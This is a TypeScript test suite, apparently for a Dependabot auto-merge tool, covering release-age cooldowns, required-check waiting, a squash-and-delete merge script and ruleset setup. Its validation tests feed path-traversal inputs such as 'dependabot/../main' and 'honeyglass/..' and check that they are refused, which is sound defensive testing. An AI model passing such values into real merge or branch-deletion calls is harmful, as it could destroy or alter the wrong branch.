      'action.yml': [actionText(OLD_PIN), actionText(pinOf(SETUP_NODE, V720, '8.0.0'))],
    });
    await assertLeft(/is "version-update:semver-major"/);
    assert.equal(requests.some(isActionRead), false);
  });

  test('sends no request to an action for an npm update', async () => {
    await assertMerges(WEEKLY_MOVES);
    assert.equal(requests.some(isActionRead), false);
  });
});

describe('actionFactsOf, the bound of the reads', () => {
  const READ = [
    {
      name: SETUP_NODE,
      from: { sha: V700, version: '7.0.0' },
      to: { sha: V720, version: '7.2.0' },
    },
  ];
  const API = () => ({ url: apiUrl, token: 'test-token', step: STEP });

  test('starts no request once the reads took longer than the bound', async () => {
    servePins();
    const answered = answers.get(repositoryKey(SETUP_NODE));
    answers.set(repositoryKey(SETUP_NODE), { ...(answered as Answer), delayMs: 300 });
    const facts = await actionFactsOf(API(), READ, 100);
    assert.ok(isRefusal(facts));
    assert.equal(facts.kind, 'retry');
    assert.match(facts.reason, /went on for 0\.1 s, and no further request starts/);
    assert.deepEqual(
      requests.map(({ key }) => key),
      [repositoryKey(SETUP_NODE)],
    );
  });

  test('reads every fact within the bound', async () => {
    servePins();
    const release = answers.get(releaseKey(SETUP_NODE, '7.2.0')) as Answer;
    const { published_at: published } = release.body as { published_at: string };
    const facts = await actionFactsOf(API(), READ, 10_000);
    assert.deepEqual(facts, {
      [SETUP_NODE]: {
        id: 189476904,
        name: SETUP_NODE,
        tags: {
          '7.0.0': { type: 'commit', sha: V700 },
          '7.2.0': { type: 'commit', sha: V720 },
        },
        releases: {
          '7.2.0': {
            tagName: 'v7.2.0',
            draft: false,
            prerelease: false,
            immutable: true,
            publishedAt: Date.parse(published),
          },
        },
        commits: { [V720]: { status: 'behind', using: { '': 'node24' } } },
      },
    });
  });

  test('refuses a pin outside the grammar as a bug, before any request', async () => {
    const facts = await actionFactsOf(
      API(),
      READ.map(read => ({ ...read, name: `${SETUP_NODE}/..` })),
      10_000,
    );
    assert.ok(isRefusal(facts));
    assert.equal(facts.kind, 'bug');
    assert.deepEqual(requests, []);
  });
});

describe('verdictOf, the age of an action release', () => {
  const NOW = Date.parse('2026-12-11T12:00:00Z');
  const PULL_REQUEST = {
    author: DEPENDABOT,
    sender: DEPENDABOT,
    base: 'main',
    head: HEAD,
    headBranch: 'dependabot/github_actions/all-actions-9e5c72f88c',
    repository: 'honeyglass/actions',
    headRepository: 'honeyglass/actions',
    defaultBranch: 'main',
  };
  const COMMIT = { sha: HEAD, author: DEPENDABOT, verified: true, parents: [PARENT] };
  const FILE = [{ path: 'action.yml', status: 'modified' }];
  const CHANGE = [{ path: 'action.yml', before: actionText(OLD_PIN), after: actionText(NEW_PIN) }];
  // GitHub's facts of the move, its release published at the given time.
  const factsAt = (publishedAt: number | null): ActionFacts => ({
    [SETUP_NODE]: {
      id: 189476904,
      name: SETUP_NODE,
      tags: { '7.0.0': { type: 'commit', sha: V700 }, '7.2.0': { type: 'commit', sha: V720 } },
      releases: {
        '7.2.0': {
          tagName: 'v7.2.0',
          draft: false,
          prerelease: false,
          immutable: true,
          publishedAt,
        },
      },
      commits: { [V720]: { status: 'behind', using: { '': 'node24' } } },
    },
  });
  const verdictAt = (publishedAt: number | null, now = NOW) =>
    verdictOf(PULL_REQUEST, [COMMIT], FILE, CHANGE, {}, factsAt(publishedAt), now);

  // Dependabot proposes an action's release after its cooldown, so the cooldown of each
  // github-actions entry is the age the rule merges at: no less, or a pull request opens that waits
  // and nothing judges it again.
  test("holds Dependabot's cooldown for actions at the age the rule merges at", async () => {
    const { updates } = z
      .object({
        updates: z.array(
          z.object({
            'package-ecosystem': z.string(),
            cooldown: z.object({ 'default-days': z.number().int() }),
          }),
        ),
      })
      .parse(parse(readFileSync(join(ROOT, '.github/dependabot.yml'), 'utf8')));
    const entries = updates.filter(entry => entry['package-ecosystem'] === 'github-actions');
    assert.equal(entries.length > 0, true);
    for (const { cooldown } of entries) {
      const minutes = cooldown['default-days'] * 1440;
      assert.equal((await verdictAt(NOW - minutes * MINUTE)).merge, true);
      assert.equal((await verdictAt(NOW - (minutes - 1) * MINUTE)).merge, false);
    }
  });

  test('merges a release public for exactly 14 days, and one a minute longer', async () => {
    for (const minutes of [20_160, 20_161])
      assert.deepEqual(await verdictAt(NOW - minutes * MINUTE), {
        merge: true,
        updates: [
          {
            name: SETUP_NODE,
            from: '7.0.0',
            to: '7.2.0',
            updateType: 'version-update:semver-minor',
            sha: V720,
            releaseAge: minutes,
          },
        ],
      });
  });

  const waits: [string, number | null, number, string][] = [
    [
      '14 days less a minute',
      NOW - 20_159 * MINUTE,
      NOW,
      'public for 13 days; it merges from 14 days on, with a later pull request',
    ],
    ['a publish time after the clock', NOW + MINUTE, NOW, "published after the check's clock"],
    [
      'a clock that is no number',
      NOW - 30 * DAY_MS,
      Number.NaN,
      "and its publish time or the check's clock is no number",
    ],
    ['no publish time', null, NOW, "and its publish time or the check's clock is no number"],
  ];
  for (const [name, publishedAt, now, end] of waits)
    test(`leaves a release of ${name} to the person`, async () => {
      assert.deepEqual(await verdictAt(publishedAt, now), {
        merge: false,
        reason: `"actions/setup-node" 7.0.0 → 7.2.0: the immutable release v7.2.0, ${end}`,
      });
    });

  test('names no pin to read for a facts-less first pass that waits, and each pin of one that passes', async () => {
    const major = [
      {
        path: 'action.yml',
        before: actionText(OLD_PIN),
        after: actionText(pinOf(SETUP_NODE, V720, '8.0.0')),
      },
    ];
    assert.deepEqual(await actionReadsOf(PULL_REQUEST, [COMMIT], FILE, major), []);
    assert.deepEqual(await actionReadsOf(PULL_REQUEST, [COMMIT], FILE, CHANGE), [
      {
        name: SETUP_NODE,
        from: { sha: V700, version: '7.0.0' },
        to: { sha: V720, version: '7.2.0' },
      },
    ]);
    assert.deepEqual(await registryReadsOf(PULL_REQUEST, [COMMIT], FILE, CHANGE), []);
  });
});

const CHECK_RUNS = `GET /repos/${REPOSITORY}/commits/${HEAD}/check-runs?filter=latest&per_page=100`;
const ACTIONS = 15368;

// A check run of the head commit, finished with the conclusion unless it is null.
const checkRun = (id: number, name: string, conclusion: string | null, app = ACTIONS) => ({
  id,
  name,
  status: conclusion === null ? 'in_progress' : 'completed',
  conclusion,
  app: { id: app },
});

// GitHub's answer with the runs it lists and the number it counts, every run listed by default.
const checkRuns = (runs: unknown[], total = runs.length) => ({
  total_count: total,
  check_runs: runs,
});

const TWO_REQUIRED = [
  {
    type: 'required_status_checks',
    parameters: {
      required_status_checks: [{ context: 'checks (ubuntu-latest)' }, { context: 'skill' }],
    },
  },
];

describe('wait', () => {
  const wait = (...args: string[]) =>
    run(['wait', '--interval-ms', '10', ...args], { GITHUB_EVENT_PATH: eventFile() });

  test('passes once every required check finished with a passing conclusion', async () => {
    answers.set(RULES, { status: 200, body: TWO_REQUIRED });
    answers.set(CHECK_RUNS, [
      { status: 200, body: checkRuns([checkRun(1, 'checks (ubuntu-latest)', null)]) },
      {
        status: 200,
        body: checkRuns([
          checkRun(2, 'checks (ubuntu-latest)', 'success'),
          checkRun(3, 'skill', 'skipped'),
          checkRun(4, 'merge', null),
        ]),
      },
    ]);
    const result = await wait();
    assert.equal(result.status, 0, result.stderr);
    assert.equal(result.output, 'passed=true\n');
    assert.equal(result.stdout, 'the required checks passed\n');
  });

  test('leaves the pull request to the person when a required check failed', async () => {
    answers.set(RULES, { status: 200, body: TWO_REQUIRED });
    answers.set(CHECK_RUNS, {
      status: 200,
      body: checkRuns([
        checkRun(2, 'checks (ubuntu-latest)', 'failure'),
        checkRun(3, 'skill', null),
      ]),
    });
    const result = await wait();
    assert.equal(result.status, 0, result.stderr);
    assert.equal(result.output, 'passed=false\n');
    assert.match(
      result.stdout,
      /^no merge, left to the person: "checks \(ubuntu-latest\)" ended with "failure"/,
    );
  });

  test('counts the newest run of a check, not an older one that failed', async () => {
    answers.set(RULES, { status: 200, body: REQUIRED_CHECKS });
    answers.set(CHECK_RUNS, {
      status: 200,
      body: checkRuns([
        checkRun(9, 'checks (ubuntu-latest)', 'success'),
        checkRun(5, 'checks (ubuntu-latest)', 'failure'),
      ]),
    });
    const result = await wait();
    assert.equal(result.output, 'passed=true\n');
  });

  // A page that does not hold every run GitHub counts: the required check's older success on it,
  // its newer failure behind it.
  const cut: [string, unknown[], number][] = [
    [
      'a full page of 100 of 101 runs',
      [
        checkRun(2, 'checks (ubuntu-latest)', 'success'),
        ...Array.from({ length: 99 }, (_, index) =>
          checkRun(100 + index, `lint ${index}`, 'success'),
        ),
      ],
      101,
    ],
    ['a page of 1 of 2 runs', [checkRun(2, 'checks (ubuntu-latest)', 'success')], 2],
  ];
  for (const [name, runs, total] of cut) {
    test(`refuses ${name} before it judges the checks, and writes no merge`, async () => {
      answers.set(RULES, { status: 200, body: REQUIRED_CHECKS });
      answers.set(CHECK_RUNS, { status: 200, body: checkRuns(runs, total) });
      const result = await wait();
      assert.equal(result.status, 2);
      assert.equal(result.output, '');
      assert.equal(result.stdout, '');
      assert.deepEqual(refusalOf(result.stderr), { kind: 'ask', step: STEP });
      const found = readRefusal(result.stderr.split('\n').slice(1, -2).join('\n'));
      assert.equal(
        found?.reason,
        `GitHub counts ${total} check runs of the commit ${HEAD} but listed ${runs.length}, so a newer run of a required check may stand on a later page`,
      );
      assert.equal(found?.state, 'Nothing was merged.');
    });
  }

  test('refuses check runs answered with no body, and writes no merge', async () => {
    answers.set(RULES, { status: 200, body: REQUIRED_CHECKS });
    answers.set(CHECK_RUNS, { status: 200 });
    const result = await wait();
    assert.equal(result.status, 2);
    assert.equal(result.output, '');
    assert.deepEqual(refusalOf(result.stderr), { kind: 'bug', step: STEP });
    // The empty body reads as null, which the schema of the check runs refuses.
    assert.match(result.stderr, /: the JSON does not match its schema at "its top"/);
  });

  test('refuses once the time runs out, as a check of another app does not count', async () => {
    answers.set(RULES, { status: 200, body: REQUIRED_CHECKS });
    answers.set(CHECK_RUNS, {
      status: 200,
      body: checkRuns([checkRun(2, 'checks (ubuntu-latest)', 'success', 99)]),
    });
    const result = await wait('--timeout-ms', '50');
    assert.equal(result.status, 2);
    assert.equal(result.output, '');
    assert.deepEqual(refusalOf(result.stderr), { kind: 'retry', step: STEP });
  });

  test('refuses an interval that is no number of milliseconds', async () => {
    const result = await run(['wait', '--interval-ms', 'soon'], { GITHUB_EVENT_PATH: eventFile() });
    assert.equal(result.status, 2);
    assert.deepEqual(refusalOf(result.stderr), { kind: 'fix', step: STEP });
    assert.deepEqual(requests, []);
  });
});

describe('merge.sh', () => {
  const MERGE_SH = join(ROOT, 'dependabot-auto-merge/merge/merge.sh');
  // A gh on PATH that logs each call and answers PUT and DELETE as the case's variables say.
  const bin = mkdtempSync(join(scratch, 'bin.'));
  writeFileSync(
    join(bin, 'gh'),
    [
      '#!/usr/bin/env bash',
      'printf "%s\\n" "$*" >> "$GH_LOG"',
      'case "$3" in',
      '  PUT) if [ -n "${GH_PUT_ERROR:-}" ]; then echo "$GH_PUT_ERROR" >&2; exit 1; fi',
      '       echo "${GH_PUT_ANSWER:-true}" ;;',
      '  DELETE) if [ -n "${GH_DELETE_ERROR:-}" ]; then echo "$GH_DELETE_ERROR" >&2; exit 1; fi ;;',
      'esac',
      '',
    ].join('\n'),
    { mode: 0o755 },
  );
  const PUT = `api -X PUT repos/${REPOSITORY}/pulls/10/merge -f merge_method=squash -f sha=${HEAD} --jq .merged`;
  const DELETE_CALL = `api -X DELETE repos/${REPOSITORY}/git/refs/heads/${BRANCH}`;

  // The script with the job's variables and the fake gh, and the gh calls it made.
  const mergeSh = (env: Record<string, string> = {}) => {
    const log = join(mkdtempSync(join(scratch, 'gh.')), 'calls');
    writeFileSync(log, '');
    const result = spawnSync('bash', [MERGE_SH], {
      encoding: 'utf8',
      env: {
        PATH: `${bin}:${process.env['PATH'] ?? ''}`,
        GH_LOG: log,
        GH_TOKEN: 'app-token',
        REPOSITORY,
        WORKFLOW_REF: CHECK_WORKFLOW_REF,
        NUMBER: '10',
        HEAD,
        BRANCH,
        ...env,
      },
    });
    const calls = readFileSync(log, 'utf8')
      .split('\n')
      .filter(line => line !== '');
    return { status: result.status, stdout: result.stdout, stderr: result.stderr, calls };
  };

  test('squashes the head commit, then deletes the Dependabot branch', () => {
    const result = mergeSh();
    assert.equal(result.status, 0, result.stderr);
    assert.equal(result.stdout, `merged ${HEAD}\ndeleted the branch ${BRANCH}\n`);
    assert.deepEqual(result.calls, [PUT, DELETE_CALL]);
  });

  test('passes when Dependabot deleted the branch first', () => {
    const result = mergeSh({ GH_DELETE_ERROR: 'gh: Reference does not exist (HTTP 422)' });
    assert.equal(result.status, 0, result.stderr);
    assert.match(result.stdout, /deleted the branch/);
  });

  test('fails when GitHub refuses to delete the branch after the merge', () => {
    const result = mergeSh({ GH_DELETE_ERROR: 'gh: Resource not accessible (HTTP 403)' });
    assert.equal(result.status, 1);
    assert.match(result.stderr, /the pull request was merged/);
  });

  test('fails, and deletes nothing, when GitHub refuses the merge', () => {
    const result = mergeSh({ GH_PUT_ERROR: 'gh: Repository rule violations found (HTTP 405)' });
    assert.equal(result.status, 1);
    assert.deepEqual(result.calls, [PUT]);
  });

  test('fails when GitHub answers the merge without merging', () => {
    const result = mergeSh({ GH_PUT_ANSWER: 'false' });
    assert.equal(result.status, 1);
    assert.deepEqual(result.calls, [PUT]);
  });

  test('keeps a branch outside dependabot/', () => {
    const result = mergeSh({ BRANCH: 'feature/logo' });
    assert.equal(result.status, 0, result.stderr);
    assert.equal(result.stdout, `merged ${HEAD}\nkept the branch feature/logo\n`);
    assert.deepEqual(result.calls, [PUT]);
  });

  const malformed: [string, Record<string, string>][] = [
    ['a head that is no commit id', { HEAD: 'main' }],
    ['a number with a path in it', { NUMBER: '10/../11' }],
    ['a repository that is no owner/name', { REPOSITORY: 'oriko' }],
    ['a repository named ..', { REPOSITORY: 'honeyglass/..' }],
    ['a repository named .', { REPOSITORY: 'honeyglass/.' }],
    [
      'a CI workflow that runs the action',
      { WORKFLOW_REF: `${REPOSITORY}/.github/workflows/ci.yml@refs/pull/10/merge` },
    ],
    [
      'the workflow template of another repository',
      {
        WORKFLOW_REF: `octo-org/oriko/.github/workflows/dependabot-auto-merge.yml@refs/heads/main`,
      },
    ],
    [
      "a workflow whose name starts with the workflow template's",
      {
        WORKFLOW_REF: `${REPOSITORY}/.github/workflows/dependabot-auto-merge.yml.yml@refs/pull/1/merge`,
      },
    ],
    ['no workflow', { WORKFLOW_REF: '' }],
    ['a branch that climbs out of refs/heads', { BRANCH: 'dependabot/../main' }],
    ['a branch with a space', { BRANCH: 'dependabot/x y' }],
  ];
  for (const [name, env] of malformed) {
    test(`stops before any request for ${name}`, () => {
      const result = mergeSh(env);
      assert.equal(result.status, 2);
      assert.deepEqual(result.calls, []);
    });
  }
});

describe('setup', () => {
  const setup = (...checks: string[]) =>
    run(['setup', REPOSITORY, '--', ...checks], { GITHUB_OUTPUT: '' });

  // The ruleset 'main: required checks' as GitHub holds it after a write, as the repositories'
  // rulesets read on 2026-12-11 hold it: no id for the role OrganizationAdmin.
  const heldChecks = (id: number, contexts: string[]) => ({
    id,
    name: 'main: required checks',
    target: 'branch',
    source_type: 'Repository',
    source: REPOSITORY,
    enforcement: 'active',
    conditions: { ref_name: { exclude: [], include: ['~DEFAULT_BRANCH'] } },
    rules: [
      {
        parameters: {
          do_not_enforce_on_create: false,
          required_status_checks: contexts.map(context => ({ context, integration_id: 15368 })),
          strict_required_status_checks_policy: false,
        },
        type: 'required_status_checks',
      },
    ],
    bypass_actors: [{ actor_id: null, actor_type: 'OrganizationAdmin', bypass_mode: 'always' }],
  });

  test('creates the ruleset of the required checks', async () => {
    answers.set(`GET ${RULESETS}?includes_parents=false&per_page=100`, { status: 200, body: [] });
    answers.set(`POST ${RULESETS}`, { status: 201, body: { id: 1, name: 'any' } });
    answers.set(`GET ${RULESETS}/1`, {
      status: 200,
      body: heldChecks(1, ['checks (ubuntu-latest)', 'checks (macos-latest)']),
    });
    const result = await setup('checks (ubuntu-latest)', 'checks (macos-latest)');
    assert.equal(result.status, 0, result.stderr);
    assert.deepEqual(result.stdout.trim().split('\n'), [
      'honeyglass/oriko: ruleset "main: required checks" created',
    ]);
    const [, checks] = requests;
    const body = z
      .object({ rules: z.array(z.unknown()), bypass_actors: z.array(z.unknown()) })
      .parse(checks?.body);
    assert.deepEqual(body.bypass_actors, [
      { actor_id: 1, actor_type: 'OrganizationAdmin', bypass_mode: 'always' },
    ]);
    assert.deepEqual(body.rules, [
      {
        type: 'required_status_checks',
        parameters: {
          strict_required_status_checks_policy: false,
          do_not_enforce_on_create: false,
          required_status_checks: [
            { context: 'checks (ubuntu-latest)', integration_id: 15368 },
            { context: 'checks (macos-latest)', integration_id: 15368 },
          ],
        },
      },
    ]);
  });

  test('replaces a ruleset of the same name', async () => {
    answers.set(`GET ${RULESETS}?includes_parents=false&per_page=100`, {
      status: 200,
      body: [
        { id: 26521478, name: 'main: only the person' },
        { id: 26521479, name: 'main: required checks' },
      ],
    });
    answers.set(`PUT ${RULESETS}/26521479`, { status: 200, body: { id: 26521479, name: 'any' } });
    answers.set(`GET ${RULESETS}/26521479`, {
      status: 200,
      body: heldChecks(26521479, ['checks (ubuntu-latest)']),
    });
    const result = await setup('checks (ubuntu-latest)');
    assert.equal(result.status, 0, result.stderr);
    assert.equal(result.stdout, 'honeyglass/oriko: ruleset "main: required checks" replaced\n');
    assert.deepEqual(
      requests.map(({ key }) => key),
      [
        `GET ${RULESETS}?includes_parents=false&per_page=100`,
        `PUT ${RULESETS}/26521479`,
        `GET ${RULESETS}/26521479`,
      ],
    );
  });

  test('stops at a ruleset GitHub holds without a required check it sent, and names the field', async () => {
    answers.set(`GET ${RULESETS}?includes_parents=false&per_page=100`, { status: 200, body: [] });
    answers.set(`POST ${RULESETS}`, { status: 201, body: { id: 1, name: 'any' } });
    answers.set(`GET ${RULESETS}/1`, {
      status: 200,
      body: heldChecks(1, ['checks (ubuntu-latest)']),
    });
    const result = await setup('checks (ubuntu-latest)', 'skill');
    assert.equal(result.status, 2);
    assert.equal(result.stdout, '');
    assert.deepEqual(refusalOf(result.stderr), { kind: 'ask', step: STEP });
    assert.equal(requests.at(-1)?.key, `GET ${RULESETS}/1`);
    const found = readRefusal(result.stderr.split('\n').slice(1, -2).join('\n'));
    assert.match(found?.reason ?? '', /"main: required checks" of honeyglass\/oriko with rules /);
    assert.equal(
      found?.state,
      'Written before the failure: honeyglass/oriko: ruleset "main: required checks" created. A re-run of setup writes them all again.',
    );
  });

  // The repository's rulesets on one page, 'main: required checks' among them: 99 or fewer leave
  // the list whole, a full page of 100 may hide the name on the next page.
  const rulesetPage = (count: number) => [
    { id: 26521479, name: 'main: required checks' },
    ...Array.from({ length: count - 1 }, (_, index) => ({
      id: 100 + index,
      name: `team ${index}`,
    })),
  ];

  test('replaces its ruleset beside 98 others', async () => {
    answers.set(`GET ${RULESETS}?includes_parents=false&per_page=100`, {
      status: 200,
      body: rulesetPage(99),
    });
    answers.set(`PUT ${RULESETS}/26521479`, { status: 200, body: { id: 26521479, name: 'any' } });
    answers.set(`GET ${RULESETS}/26521479`, {
      status: 200,
      body: heldChecks(26521479, ['checks (ubuntu-latest)']),
    });
    const result = await setup('checks (ubuntu-latest)');
    assert.equal(result.status, 0, result.stderr);
    assert.equal(result.stdout, 'honeyglass/oriko: ruleset "main: required checks" replaced\n');
  });

  test('refuses a full page of 100 rulesets before it writes anything', async () => {
    answers.set(`GET ${RULESETS}?includes_parents=false&per_page=100`, {
      status: 200,
      body: rulesetPage(100),
    });
    answers.set(`PUT ${RULESETS}/26521479`, { status: 200, body: { id: 26521479, name: 'any' } });
    answers.set(`POST ${RULESETS}`, { status: 201, body: { id: 1, name: 'any' } });
    const result = await setup('checks (ubuntu-latest)');
    assert.equal(result.status, 2);
    assert.equal(result.stdout, '');
    assert.deepEqual(refusalOf(result.stderr), { kind: 'ask', step: STEP });
    const found = readRefusal(result.stderr.split('\n').slice(1, -2).join('\n'));
    assert.equal(
      found?.reason,
      'GitHub lists 100 rulesets of honeyglass/oriko, a full page of 100, so one named "main: required checks" may stand on a later page',
    );
    assert.equal(found?.state, 'Nothing was written.');
    assert.deepEqual(
      requests.map(({ key }) => key),
      [`GET ${RULESETS}?includes_parents=false&per_page=100`],
    );
  });

  test('refuses two rulesets of its name before it writes anything', async () => {
    answers.set(`GET ${RULESETS}?includes_parents=false&per_page=100`, {
      status: 200,
      body: [
        { id: 26521479, name: 'main: required checks' },
        { id: 26521480, name: 'main: required checks' },
      ],
    });
    answers.set(`PUT ${RULESETS}/26521479`, { status: 200, body: { id: 26521479, name: 'any' } });
    const result = await setup('checks (ubuntu-latest)');
    assert.equal(result.status, 2);
    assert.equal(result.stdout, '');
    assert.deepEqual(refusalOf(result.stderr), { kind: 'ask', step: STEP });
    const found = readRefusal(result.stderr.split('\n').slice(1, -2).join('\n'));
    assert.equal(
      found?.reason,
      'GitHub lists 2 rulesets of honeyglass/oriko named "main: required checks", and setup writes a single one of each name',
    );
    assert.equal(found?.state, 'Nothing was written.');
    assert.deepEqual(
      requests.map(({ key }) => key),
      [`GET ${RULESETS}?includes_parents=false&per_page=100`],
    );
  });

  test('asks for a later run when GitHub answers a conflict to the ruleset', async () => {
    answers.set(`GET ${RULESETS}?includes_parents=false&per_page=100`, { status: 200, body: [] });
    answers.set(`POST ${RULESETS}`, { status: 409, body: { message: 'Conflict' } });
    const result = await setup('checks (ubuntu-latest)');
    assert.equal(result.status, 2);
    assert.equal(result.stdout, '');
    assert.deepEqual(refusalOf(result.stderr), { kind: 'retry', step: STEP });
  });

  const refused: [string, string[]][] = [
    ['no check', ['setup', REPOSITORY, '--']],
    ['an app id before the checks', ['setup', REPOSITORY, '1234567', '--', 'checks']],
    ['a repository that is no owner/name', ['setup', 'oriko', '--', 'checks']],
    ['a repository named ..', ['setup', 'honeyglass/..', '--', 'checks']],
    ['a repository named .', ['setup', 'honeyglass/.', '--', 'checks']],
    ['an unknown command', ['merge']],
  ];
  for (const [name, args] of refused) {
    test(`refuses ${name}`, async () => {
      const result = await run(args);
      assert.equal(result.status, 2);
      assert.deepEqual(refusalOf(result.stderr), { kind: 'fix', step: STEP });
      assert.deepEqual(requests, []);
    });
  }
});
